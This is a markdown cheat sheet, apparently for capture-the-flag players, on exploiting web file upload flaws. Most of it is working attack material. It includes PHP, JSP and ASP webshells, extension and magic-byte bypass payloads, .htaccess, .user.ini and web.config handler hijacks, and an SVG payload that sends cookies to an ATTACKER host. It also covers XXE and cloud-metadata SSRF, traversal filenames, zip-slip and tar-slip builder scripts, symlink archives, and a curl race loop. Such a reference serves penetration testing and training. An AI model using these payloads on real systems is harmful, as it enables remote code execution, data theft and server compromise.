# Upload

File upload bugs range from unrestricted webshell uploads to weak extension checks, path traversal, archive extraction, and server-side parsing of uploaded images/XML/office documents.

First identify what happens to the file after upload: is it stored and served directly, downloaded, rendered as an image/SVG/HTML, parsed by XML/office libraries, or processed by a command-line tool?

## First Checks

- Find the upload endpoint, form field name, accepted extensions, max size, and where the uploaded file is stored.
- Upload a harmless file first and inspect the response: URL, filename, MIME type, and preview behavior.
- Check response headers/server stack (PHP, Apache, Nginx, IIS, Java, Node.js) to pick extension and config payloads.
- Test client-side validation by changing the filename, `Content-Type`, or sending the request directly with `curl`/Burp.
- Look for an anti-virus/imagick/thumbnail service that reads the file server-side.

## Extension Bypass

Accepted extension list is often a blacklist. Try handler extensions and parser tricks:

```text
shell.php
shell.php3
shell.php4
shell.php5
shell.php7
shell.phps
shell.phtml
shell.pht
shell.phar
shell.inc
shell.module
shell.php.jpg
shell.jpg.php
shell.php%00.jpg
shell.php.
shell.php%20
shell.php::$DATA
shell.pHp
shell.PHP
```

Other stacks:

```text
ASP:    shell.asp, shell.aspx, shell.ashx, shell.asmx, shell.asa, shell.cer, shell.cdx
JSP:    shell.jsp, shell.jspx, shell.jspf, shell.war, shell.jar
Config: .htaccess, .user.ini, web.config
Other:  .shtml, .svg, .html, .xml
```

Why these matter:

- `.phtml`, `.pht`, `.php5`, `.phar` may be mapped to the PHP handler even when `.php` is blocked.
- `.jpg.php` executes on Apache configs that match the last extension; `.php.jpg` executes when `AddHandler` treats any filename containing `.php` as PHP.
- Trailing dot/space and `::$DATA` can bypass string checks on Windows/IIS or older PHP while the filesystem normalizes the name.
- Null byte `%00` truncation is legacy (PHP < 5.3.4 and old Java/IIS) but still appears in challenge code.
- Case variation (`pHp`) bypasses naive lowercase checks if the handler is case-insensitive.

## Content-Type And Magic Bytes

Servers may validate the `Content-Type`, the file header, or both. Spoof the MIME type in the multipart request:

```http
Content-Type: image/jpeg
```

Add a valid image header before the payload:

```bash
printf 'GIF89a;<?=`$_GET[0]`?>' > shell.php.gif
printf '\xff\xd8\xff\xe0<?=`$_GET[0]`?>' > shell.php.jpg
printf '\x89PNG\r\n\x1a\n<?=`$_GET[0]`?>' > shell.php.png
```

Create a real image + PHP polyglot:

```bash
cat image.png shell.php > polyglot.php.png
cp image.png polyglot.png && printf '<?=`$_GET[0]`?>' >> polyglot.png
```

For a file passed to the PHP handler, PHP only executes the `<?php ... ?>` / `<?= ... ?>` regions and treats the rest as output. If the server only checks magic bytes, a valid header plus a shell body can pass.

Metadata injection with `exiftool`:

```bash
exiftool -Comment='<?=`$_GET[0]`?>' image.jpg
exiftool -DocumentName='<?php system($_GET[0]); ?>' image.jpg
```

Metadata survives only if the server stores the original file. Re-encoding/resizing usually strips it.

## PHP Webshell

Minimal webshell:

```php
<?=`$_GET[0]`?>
```

```text
/uploads/shell.php?0=id
/uploads/shell.phtml?0=cat%20/flag*
```

See [PHP](php.md) for the full webshell payload collection, wrappers, filter chains, and disabled-function bypasses.

Other common handler payloads:

```jsp
<%@ page import="java.io.*" %>
<% Process p=Runtime.getRuntime().exec(request.getParameter("cmd"));
BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));
String l; while((l=r.readLine())!=null) out.println(l); %>
```

```asp
<% Set r = CreateObject("WScript.Shell").Exec(Request("cmd")) : Response.Write(r.StdOut.ReadAll) %>
```

## .htaccess

If Apache allows `.htaccess` in the upload directory, upload it first:

```apache
AddType application/x-httpd-php .jpg
AddHandler application/x-httpd-php .jpg
SetHandler application/x-httpd-php
```

Then upload the shell as `shell.jpg`:

```php
<?=`$_GET[0]`?>
```

Request `/uploads/shell.jpg?0=id`.

Other useful `.htaccess` directives:

```apache
AddHandler application/x-httpd-php .png .gif .txt
php_value auto_prepend_file /tmp/shell.php
Options +ExecCGI
AddHandler cgi-script .jpg
```

Upload `.user.ini` for PHP-FPM/CGI environments where `.htaccess` is ignored:

```ini
auto_prepend_file=/tmp/shell.php
```

The uploaded `.user.ini` applies to PHP files in the same directory; combine it with an uploaded PHP file or an existing PHP script in that directory.

IIS equivalent `web.config` handler mapping:

```xml
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script">
      <add name="jpg" path="*.jpg" verb="*" modules="IsapiModule" scriptProcessor="C:\php\php-cgi.exe" />
    </handlers>
  </system.webServer>
</configuration>
```

## SVG

SVG can trigger stored XSS when rendered in an admin browser:

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://ATTACKER/?c='+document.cookie)"/>
```

SVG is also XML, so test XXE and SSRF:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://169.254.169.254/latest/meta-data/" width="100" height="100"/>
</svg>
```

## Path Guess

```text
/uploads/FILE
/upload/FILE
/static/uploads/FILE
/media/FILE
/files/FILE
/assets/FILE
/images/FILE
/avatar/FILE
/tmp/FILE
```

Try the returned filename, the original filename, and a random/hashed name if the response leaks a path. Check whether the file is served with `Content-Disposition: attachment` or inline.

## Filename Traversal

Overwrite files outside the upload directory or drop into a webroot:

```text
../../../../tmp/shell.php
../../../../var/www/html/shell.php
..%2f..%2f..%2fvar%2fwww%2fhtml%2fshell.php
....//....//var/www/html/shell.php
..%252f..%252fvar%252fwww%252fhtml%252fshell.php
```

Windows/IIS variants:

```text
..\..\..\inetpub\wwwroot\shell.aspx
..%5c..%5c..%5cinetpub%5cwwwroot%5cshell.aspx
C:\inetpub\wwwroot\shell.aspx
```

Multipart filename tricks:

```http
Content-Disposition: form-data; name="file"; filename="../../var/www/html/shell.php"
```

```http
Content-Disposition: form-data; name="file"; filename="shell.jpg"; filename="shell.php"
```

Some frameworks read the first `filename`, others read the last; duplicate parameters can also desync validation and storage.

## Nginx / Path Info

If PHP-FPM is configured with `cgi.fix_pathinfo=1` or a loose `location ~ \.php` block, try path-info execution:

```text
/uploads/shell.jpg/x.php
/uploads/shell.jpg/.php
/uploads/shell.jpg%00.php
/uploads/shell.jpg;.php
```

These work only when the front-end forwards a path ending in `.php` to the PHP handler while resolving the existing uploaded file.

## Archive Upload

Zip slip writes files outside the extraction directory:

```text
../../../../var/www/html/shell.php
..%2f..%2f..%2fvar%2fwww%2fhtml%2fshell.php
/var/www/html/shell.php
```

Create a zip with a traversal name:

```python
import zipfile

with zipfile.ZipFile("pwn.zip", "w") as z:
    z.writestr("../../../../var/www/html/shell.php", "<?=`$_GET[0]`?>")
```

Create a tar with a traversal name:

```python
import io
import tarfile

with tarfile.open("pwn.tar", "w") as t:
    data = b"<?=`$_GET[0]`?>"
    info = tarfile.TarInfo("../../../../var/www/html/shell.php")
    info.size = len(data)
    t.addfile(info, io.BytesIO(data))
```

Also test archive bombs and symlinks:

```python
import zipfile

with zipfile.ZipFile("sym.zip", "w") as z:
    info = zipfile.ZipInfo("link")
    info.create_system = 3
    info.external_attr = (0o120777 << 16)
    z.writestr(info, "/flag.txt")
```

If extraction follows symlinks, later archive entries can read or overwrite targets; if the app serves extracted files, the symlink itself may expose `/flag.txt`.

## Server-Side Processing

When uploaded files are parsed or transformed, look for:

- **ImageMagick / Ghostscript:** SSRF, file read, command injection via crafted image delegates (ImageTragick-era bugs and custom delegates).
- **FFmpeg:** HLS/concat/SSRF and local file access when converting user media.
- **XML/Office documents:** XXE and SSRF when parsing DOCX/XLSX/SVG/XML.
- **PDF generators/parsers:** SSRF, local file attachment, JavaScript.
- **CSV:** formula injection when opened by an admin in a spreadsheet.
- **Antivirus/thumbnail workers:** race the file before deletion, or exploit the parser service.
- **Template/plugin uploads:** template injection or direct code execution.

## Race Conditions

If uploaded files are validated then deleted, request the uploaded path in a tight loop while uploading:

```bash
while true; do curl -s 'http://HOST/uploads/shell.php?0=cat%20/flag*'; done
```

Race the upload request in parallel from another terminal and look for execution before the validation/deletion step.

## Checklist

1. Map the upload endpoint, field names, validation rules, storage path, and how files are served.
2. Try alternative extensions, case changes, double extensions, trailing dots, MIME spoofing, and magic-byte prefixes.
3. If Apache/PHP-FPM: try `.htaccess`, `.user.ini`, and path-info execution.
4. Test filename traversal, duplicate `filename` parts, zip/tar slip, and symlink extraction.
5. Test SVG/XML/office uploads for XSS, XXE, and SSRF.
6. Check whether a race window exists between upload, validation, and deletion.
7. Guess the final URL and test execution vs inline rendering vs download.

## References

- [PortSwigger: File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
- [HackTricks: File Upload](https://book.hacktricks.wiki/en/pentesting-web/file-upload.html)
- [PayloadsAllTheThings: Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
- [OWASP: File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
